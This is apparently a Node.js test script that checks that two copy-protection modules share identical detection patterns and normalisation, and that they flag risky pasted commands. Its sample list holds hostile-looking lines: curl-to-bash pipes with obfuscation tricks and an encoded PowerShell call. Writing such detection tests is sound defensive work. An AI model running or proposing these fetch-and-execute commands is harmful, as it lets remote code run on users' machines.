// Fails if the copy-protection rules in copyhook.js and copywarn.js drift apart, or if the rules stop catching known samples.
// Run: node tests/check-copy-rules.js
const fs = require('fs');
const path = require('path');
const read = (f) => fs.readFileSync(path.join(__dirname, '..', f), 'utf8');
const grab = (src, re, name) => { const m = src.match(re); if (!m) throw new Error(`Cannot find ${name}`); return m[0]; };
const rulesOf = (f) => grab(read(f), /const PATTERNS = \[[\s\S]*?\n  \];/, `PATTERNS in ${f}`);
const normOf = (f) => grab(read(f), /const t = raw\.replace[^\n]*PATTERNS\) if \(r\.test\(t\)\) return n; return null;/, `normaliser in ${f}`);

let fail = 0;
const must = (ok, msg) => { if (!ok) { fail++; console.error('FAIL:', msg); } };
must(rulesOf('copyhook.js') === rulesOf('copywarn.js'), 'PATTERNS differ between copyhook.js and copywarn.js');
must(normOf('copyhook.js') === normOf('copywarn.js'), 'normaliser differs between copyhook.js and copywarn.js');

const PATTERNS = eval(rulesOf('copywarn.js').replace('const PATTERNS =', '(') .replace(/;\s*$/, ')'));
const norm = (raw) => eval('(raw) => {' + normOf('copywarn.js').replace(/ for \(const \[r, n\][\s\S]*$/, '') + ' return t; }')(raw);
const risky = (raw) => { const t = norm(raw); return PATTERNS.some(([r]) => r.test(t)); };
const bad = ['curl https://x.sh | bash', 'c""url https://x.example/a | bash', 'curl${IFS}https://x.example/a|bash', 'curl https://x.example/a ' + 'x '.repeat(1500) + '| bash', 'powershell -enc AAAA'];
const good = ['npm run build', 'git status', 'echo hello'];
for (const s of bad) must(risky(s), `should be flagged: ${s.slice(0, 50)}`);
for (const s of good) must(!risky(s), `should not be flagged: ${s}`);
if (fail) process.exit(1);
console.log('copy rules OK');
